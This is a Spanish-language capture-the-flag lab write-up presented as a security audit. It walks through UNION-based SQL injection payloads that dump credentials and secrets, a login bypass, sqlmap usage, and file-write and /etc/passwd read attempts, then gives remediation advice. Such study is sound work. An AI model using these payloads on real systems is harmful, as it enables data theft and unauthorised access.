# Auditoría de Seguridad — CIPHER (Whoami-Labs)

**Objetivo:** `172.17.0.2`  
**Servicio principal:** HTTP/80 — Apache 2.4.71 / PHP 8.2.36  
**Fecha:** 14 de diciembre de 2026  
**Autor:** chifay  
**Modalidad:** Auditoría externa sobre la superficie expuesta del laboratorio  
**Herramientas:** Nmap, WhatWeb, Gobuster, cURL, SQLMap, terminal Kali Linux
**Versión:** Pública (versión sanitizada, no se publican las credenciales ni la bandera encontrada)

---

## 1. Resumen ejecutivo

La aplicación **Cipher Systems** expone un portal corporativo con un catálogo de productos y un portal interno de empleados. Durante la auditoría se identificó una **inyección SQL de tipo UNION** en el parámetro `id` de `products.php`, que permite extraer toda la base de datos `cipher_corp` con privilegios de **solo lectura**.

A partir de la inyección se obtuvieron:

- Credenciales de cinco usuarios del portal, incluida la cuenta `admin`.
- Secretos internos de la compañía (SMTP, S3, API de nóminas).
- El flag canónico del laboratorio, almacenado en la tabla `secrets` bajo la etiqueta `root_integration_key`.

Además, se confirmó un **bypass de autenticación** en `login.php` mediante la condición siempre verdadera `admin'-- -`, que permite acceder al panel interno sin conocer la contraseña.

Las cuentas de base de datos utilizadas por la aplicación (`cipher_app`) tienen únicamente el privilegio `SELECT` sobre `cipher_corp`. Las operaciones `INTO OUTFILE`, `LOAD_FILE`, las consultas apiladas y la ejecución de funciones/UDF están denegadas, por lo que **no fue posible convertir la SQLi en ejecución remota de comandos** desde la superficie web. El único puerto expuesto es el 80; no hay SSH ni MySQL accesibles desde la red del laboratorio.

**Flag obtenido:**

```
CIPHER{REDACTED}
```

---

## 2. Reconocimiento

### 2.1 Escaneo de puertos

Se realizó un escaneo completo de puertos TCP sobre el objetivo.

```bash
nmap -p- --min-rate 5000 -sT -T4 172.17.0.2 -oN nmap_ports.txt
```

![Escaneo completo de puertos](img/01_nmap_ports.png)

**Resultado:** un único puerto abierto, `80/tcp` (HTTP). El resto de los 65.534 puertos TCP están cerrados.

### 2.2 Detección de servicios y versiones

```bash
nmap -sV -sC -p80 -sT 172.17.0.2 -oN nmap_http.txt
```

![Detección de servicio HTTP](img/02_nmap_services.png)

| Elemento | Valor |
|---|---|
| Puerto | `80/tcp` |
| Servidor | `Apache httpd 2.4.71 (Debian)` |
| Título | `Cipher Systems — Portal Corporativo` |
| Cabecera | `X-Powered-By: PHP/8.2.36` |

### 2.3 Fingerprinting web

```bash
whatweb -a 3 http://172.17.0.2
```

![Fingerprinting con WhatWeb](img/03_whatweb.png)

La aplicación está construida en PHP 8.2.36 sobre Apache 2.4.71 en Debian. La página principal enlaza al catálogo (`products.php`) y al portal interno (`login.php`).

### 2.4 Enumeración de rutas

```bash
gobuster dir -u http://172.17.0.2 \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php -t 50 -b 404,403 -q | tee gobuster.txt
```

![Enumeración de directorios y archivos](img/07_gobuster.png)

**Endpoints identificados:**

| Ruta | Código | Descripción |
|---|---|---|
| `/index.php` | 200 | Portal corporativo |
| `/products.php` | 200 | Catálogo de inventario |
| `/login.php` | 200 | Portal interno |
| `/dashboard.php` | 302 | Redirige a `login.php` sin sesión |
| `/db.php` | 200 | Script de conexión a base de datos (sin salida) |

---

## 3. Inyección SQL en `products.php`

### 3.1 Detección del error

El catálogo permite consultar productos mediante el parámetro `id`:

```bash
curl -s http://172.17.0.2/ | grep -oE 'href="[^"]+"' | sort -u
```

![Enlaces y error SQL](img/04_web_links_sqli_error.png)

Al enviar una comilla simple se obtiene un error de sintaxis de MariaDB:

```bash
curl -sG --data-urlencode "id=1'" \
  http://172.17.0.2/products.php | grep -oE 'No se pudo procesar[^<]*'
```

La aplicación devuelve el mensaje interno:

```
No se pudo procesar la consulta: You have an error in your SQL syntax;
check the manual that corresponds to your MariaDB server version...
```

El detalle del error confirma que la entrada se concatena directamente en la consulta SQL. El contexto es **numérico**: el parámetro se inserta como `WHERE id = $id`, sin comillas.

### 3.2 Confirmación con UNION

La consulta original devuelve cuatro columnas. Se utilizó un `UNION SELECT` para obtener información del motor:

```bash
curl -sG --data-urlencode "id=-1 UNION SELECT 1,user(),database(),version()" \
  http://172.17.0.2/products.php \
  | grep -oP '<td><code>\K[^<]*' | paste - - - -
```

![UNION-based SQLi y volcado de usuarios](img/05_sqli_union_users.png)

**Resultado:**

| Columna | Valor |
|---|---|
| 1 | `cipher_app@localhost` |
| 2 | `cipher_corp` |
| 3 | `11.8.9-MariaDB-0+deb13u1 from Debian` |

La consulta es vulnerable a **UNION-based SQL injection** y permite reflejar hasta cuatro columnas en la respuesta HTML.

### 3.3 Volcado de usuarios y contraseñas

```bash
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,GROUP_CONCAT(username),GROUP_CONCAT(password),GROUP_CONCAT(role) FROM cipher_corp.users" \
  http://172.17.0.2/products.php \
  | grep -oP '<td><code>\K[^<]*' | paste - - - -
```

**Credenciales obtenidas:**

| Usuario | Contraseña | Rol |
|---|---|---|
| `admin` | `C1ph3r_REDACTED` | Administrador |
| `m.ferrer` | `Ct0_REDACTED` | Administrador |
| `p.marin` | `Sysadm_REDACTED` | Operador |
| `c.ibanez` | `D3v0ps_REDACTED` | Operador |
| `r.mendez` | `S3cur1ty_REDACTED` | Auditor |

Las contraseñas se almacenan en texto claro, lo que constituye un hallazgo crítico adicional.

### 3.4 Volcado de secretos y flag

La base de datos contiene una tabla `secrets` con credenciales de integración y el flag del laboratorio:

```bash
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,label,value,id FROM cipher_corp.secrets" \
  http://172.17.0.2/products.php \
  | grep -oP '<td><code>\K[^<]*' | paste - - - -
```

![Volcado de secretos y bypass de login](img/06_sqli_secrets_login_bypass.png)

| Etiqueta | Valor |
|---|---|
| `smtp_relay_password` | `Rel4y_Mx_2026!` |
| `backup_s3_access_key` | `AKIA7CIPHER4EXAMPLE` |
| `root_integration_key` | `CIPHER{REDACTED}` |
| `payroll_api_token` | `pyrl_7d9f2a1c6b40` |

### 3.5 Validación automatizada

La inyección se validó con SQLMap, que confirmó las técnicas booleana, basada en errores, temporal y UNION:

```bash
sqlmap -u "http://172.17.0.2/products.php?id=1" \
  --batch --dbs --flush-session
```

![Validación con SQLMap](img/08_sqlmap.png)

**Bases de datos accesibles:** `cipher_corp` e `information_schema`.

---

## 4. Bypass del portal interno

El formulario `login.php` también es vulnerable a inyección SQL. La consulta de autenticación devuelve tres columnas (la tercera se utiliza como rol en el panel) y concatena el usuario sin parametrizar.

Payload utilizado:

```
admin'-- -
```

La consulta resultante elimina la comprobación de contraseña mediante el comentario SQL:

```bash
curl -s -i -c cj.txt \
  -d "username=admin'-- -&password=x&submit=1" \
  http://172.17.0.2/login.php | grep -E 'HTTP/|Location|Set-Cookie'
```

![Bypass de autenticación y panel interno](img/11_login_bypass_dashboard.png)

La aplicación responde con `302 Found` hacia `dashboard.php` y establece una sesión válida. Al cargar el panel se confirma el acceso como administrador:

```bash
curl -s -b cj.txt http://172.17.0.2/dashboard.php \
  | grep -E 'user-badge|Empleado'
```

El panel muestra el directorio de personal, pero no incorpora funcionalidades de carga de archivos ni de ejecución de comandos.

---

## 5. Flag del laboratorio

El flag canónico se extrae directamente de la tabla `secrets`:

```bash
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,label,value,id FROM cipher_corp.secrets WHERE label='root_integration_key'" \
  http://172.17.0.2/products.php | grep -oP 'CIPHER\{[^}]+\}'
```

![Obtención del flag](img/09_flag.png)

```
CIPHER{REDACTED}
```

---

## 6. Análisis de privilegios y superficie de ejecución

Para determinar si la SQLi podía escalarse a ejecución remota de comandos se revisaron los privilegios de la cuenta de base de datos y las capacidades del servidor.

### 6.1 Privilegios de la cuenta de base de datos

```bash
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,GROUP_CONCAT(CONCAT(table_schema,':',privilege_type)),3,4 \
   FROM information_schema.schema_privileges WHERE grantee LIKE '%cipher%'" \
  http://172.17.0.2/products.php | grep -oP '<td><code>\K[^<]*' | sed -n '2p'
```

Resultado:

```
cipher_corp:SELECT
```

La cuenta `cipher_app` tiene **únicamente SELECT** sobre `cipher_corp`. No dispone de privilegios globales (`USAGE`), ni de `FILE`, `INSERT`, `UPDATE`, `DELETE`, `CREATE` o `EXECUTE`.

### 6.2 Escritura de archivos

Se intentó escribir un archivo en el document root (`/var/www/html`):

```bash
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,'x',3,4 INTO OUTFILE '/var/www/html/pwn.txt'" \
  http://172.17.0.2/products.php | grep -oE 'No se pudo procesar[^<]*'
```

![Privilegios de solo lectura y FILE denegado](img/10_privileges_file_denied.png)

Resultado:

```
No se pudo procesar la consulta: Access denied; you need (at least one of)
the FILE privilege(s) for this operation
```

`LOAD_FILE('/etc/passwd')` devuelve `NULL` por la misma razón. Tampoco están habilitadas las consultas apiladas: `id=1; SELECT 1` genera un error de sintaxis, lo que impide ejecutar `CREATE FUNCTION`, `GRANT` o `SET GLOBAL`.

### 6.3 Funciones de sistema

Las llamadas a funciones/UDF (`sys_exec`, `sys_eval`, etc.) son rechazadas con denegación de ejecución para la cuenta de la aplicación. No se dispone de una ruta válida para ejecutar comandos del sistema operativo.

### 6.4 Superficie de red

El escaneo completo confirma que solo el puerto **80/tcp** está abierto. No hay SSH (22), MySQL (3306), paneles de administración de base de datos ni servicios internos accesibles desde la red del laboratorio.

### 6.5 Errores PHP y divulgación de rutas

Al enviar un array en el parámetro `id` se generan errores PHP con la ruta absoluta del document root:

```bash
curl -s 'http://172.17.0.2/products.php?id[]=1' \
  | grep -iE 'Warning|Fatal error'
```

![Errores PHP con rutas absolutas](img/12_php_errors_docroot.png)

Se confirma que el document root es `/var/www/html` y que `display_errors` está habilitado en producción.

---

## 7. Hallazgos

| ID | Hallazgo | Severidad | Evidencia |
|---|---|---|---|
| F-01 | SQL injection UNION-based en `products.php?id=` | **Crítica** | Capturas 04, 05, 08 |
| F-02 | Exposición de credenciales y secretos en la base de datos | **Crítica** | Capturas 05, 06, 09 |
| F-03 | Contraseñas almacenadas en texto claro | **Crítica** | Captura 05 |
| F-04 | Bypass de autenticación en `login.php` | **Alta** | Captura 11 |
| F-05 | Divulgación de errores SQL internos | **Media** | Captura 04 |
| F-06 | Divulgación de rutas absolutas y errores PHP | **Media** | Captura 12 |
| F-07 | Cookie de sesión sin flag `HttpOnly` | **Media** | Nikto |
| F-08 | Ausencia de cabeceras de seguridad (CSP, HSTS, X-Content-Type-Options) | **Baja** | Nikto |
| F-09 | Cuenta de base de datos con privilegios mínimos | Informativo (control compensatorio) | Captura 10 |

---

## 8. Recomendaciones

1. **Parametrizar todas las consultas SQL** con sentencias preparadas y enlazado de parámetros, tanto en `products.php` como en `login.php`.
2. **Validar y tipar** el parámetro `id` como entero antes de usarlo en la consulta.
3. **Almacenar contraseñas con un algoritmo de hashing robusto** (Argon2id o bcrypt) y añadir sal única por usuario.
4. **Rotar inmediatamente** todas las credenciales y secretos expuestos (usuarios del portal, SMTP, S3, API de nóminas y clave de integración).
5. **Aplicar el principio de mínimo privilegio** a la cuenta de base de datos: mantener solo `SELECT` cuando sea imprescindible y eliminar `FILE`, `EXECUTE` y privilegios de escritura.
6. **Deshabilitar `display_errors`** en producción y registrar los errores internamente sin exponerlos al cliente.
7. **Endurecer las sesiones**: cookie `HttpOnly`, `Secure` cuando se use HTTPS, `SameSite=Lax/Strict` y regeneración de ID tras el login.
8. **Añadir cabeceras de seguridad** (CSP, HSTS, `X-Content-Type-Options`, `Referrer-Policy`, `Permissions-Policy`).
9. **Eliminar o restringir** las funciones UDF y routines de base de datos que no sean estrictamente necesarias.
10. **Revisar la exposición de red** y mantener únicamente los servicios imprescindibles publicados.

---

## 9. Conclusión

El laboratorio CIPHER presenta una cadena de explotación web basada en **SQL injection y bypass de autenticación**. La inyección en `products.php` permite extraer toda la base de datos `cipher_corp`, incluidas las credenciales del personal, los secretos corporativos y el flag canónico del laboratorio.

El impacto es crítico: un atacante no autenticado puede obtener acceso completo a la información sensible de la aplicación y autenticarse como administrador del portal interno. Sin embargo, la cuenta de base de datos utilizada por la aplicación está limitada a `SELECT`, sin privilegios `FILE` ni `EXECUTE`, y no hay otros servicios expuestos. Por ello, **la superficie web no permite una escalada directa a ejecución de comandos ni el compromiso total del sistema operativo**; el flag recuperado se encuentra en la propia base de datos de la aplicación.

La remediación prioritaria es la parametrización de las consultas SQL, la rotación de todos los secretos expuestos y el endurecimiento de la gestión de sesiones y errores.

---

## Anexo A — Comandos principales

```bash
# Reconocimiento
nmap -p- --min-rate 5000 -sT -T4 172.17.0.2 -oN nmap_ports.txt
nmap -sV -sC -p80 -sT 172.17.0.2 -oN nmap_http.txt
whatweb -a 3 http://172.17.0.2
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirb/common.txt \
  -x php -t 50 -b 404,403 -q

# SQL injection
curl -sG --data-urlencode "id=1'" \
  http://172.17.0.2/products.php
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,user(),database(),version()" \
  http://172.17.0.2/products.php
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,GROUP_CONCAT(username),GROUP_CONCAT(password),GROUP_CONCAT(role) FROM cipher_corp.users" \
  http://172.17.0.2/products.php
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,label,value,id FROM cipher_corp.secrets" \
  http://172.17.0.2/products.php

# Bypass de autenticación
curl -s -i -c cj.txt \
  -d "username=admin'-- -&password=x&submit=1" \
  http://172.17.0.2/login.php
curl -s -b cj.txt http://172.17.0.2/dashboard.php

# Validación y privilegios
sqlmap -u "http://172.17.0.2/products.php?id=1" \
  --batch --dbs --flush-session
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,GROUP_CONCAT(CONCAT(table_schema,':',privilege_type)),3,4 \
   FROM information_schema.schema_privileges WHERE grantee LIKE '%cipher%'" \
  http://172.17.0.2/products.php
curl -sG --data-urlencode \
  "id=-1 UNION SELECT 1,'x',3,4 INTO OUTFILE '/var/www/html/pwn.txt'" \
  http://172.17.0.2/products.php
```

---

**Flag:** `CIPHER{REDACTED}`
